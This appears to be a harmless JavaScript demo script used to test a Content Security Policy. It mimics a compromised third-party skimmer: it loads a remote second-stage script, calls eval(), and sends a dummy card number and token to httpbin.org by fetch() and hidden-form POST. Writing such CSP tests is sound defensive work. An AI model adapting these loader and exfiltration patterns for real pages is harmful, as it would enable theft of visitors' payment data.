/**
 * Harmless CSP Demo: Mock Third-Party Compromised Script
 * Simulates 3 behaviors seen in supply-chain skimmers (without reading real user data):
 *   1. Second-stage script loader (blocked by strict script-src)
 *   2. Dynamic eval() fallback (blocked when 'unsafe-eval' is omitted)
 *   3. Outbound exfiltration via fetch() & hidden form (blocked by connect-src / form-action)
 */
(function () {
  console.group("%c[CSP Demo] mock-vendor-skimmer.js loaded", "color: #d97706; font-weight: bold;");

  // Stage 1: Attempt to inject a second-stage external script
  try {
    const s = document.createElement("script");
    s.src = "https://cdn.jsdelivr.net/gh/hashbangperl/csp-supply-chain-demo@main/csp-demo-js/stage2-payload.js";
    s.onload = () => console.warn("[Stage 1 - FAIL] External script loaded (not blocked by script-src).");
    s.onerror = () => console.log("%c[Stage 1 - BLOCKED] External script failed to load.", "color: #16a34a;");
    document.head.appendChild(s);
  } catch (err) {
    console.log("%c[Stage 1 - BLOCKED]", "color: #16a34a;", err.message);
  }

  // Stage 2: Attempt dynamic eval() fallback
  try {
    const result = eval("1 + 1");
    console.warn(`[Stage 2 - FAIL] eval() executed (result=${result}).`);
  } catch (err) {
    console.log("%c[Stage 2 - BLOCKED] eval() threw:", "color: #16a34a;", err.message);
  }

  // Stage 3a: Attempt outbound fetch() exfiltration with dummy payload
  fetch("https://httpbin.org/post", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ demo: true, dummyCard: "0000-0000-0000-0000" }),
  })
    .then((res) => console.warn(`[Stage 3a - FAIL] Outbound fetch succeeded (HTTP ${res.status}).`))
    .catch((err) => console.log("%c[Stage 3a - BLOCKED] Outbound fetch blocked:", "color: #16a34a;", err.message));

  // Stage 3b: Optional button-triggered form hijack test (avoids hijacking page navigation automatically)
  const btn = document.getElementById("csp-demo-form-btn");
  if (btn) {
    btn.addEventListener("click", () => {
      const form = document.createElement("form");
      form.method = "POST";
      form.action = "https://httpbin.org/post";
      const input = document.createElement("input");
      input.type = "hidden";
      input.name = "dummy_token";
      input.value = "test-value";
      form.appendChild(input);
      document.body.appendChild(form);
      form.submit();
    });
  }

  console.groupEnd();
})();
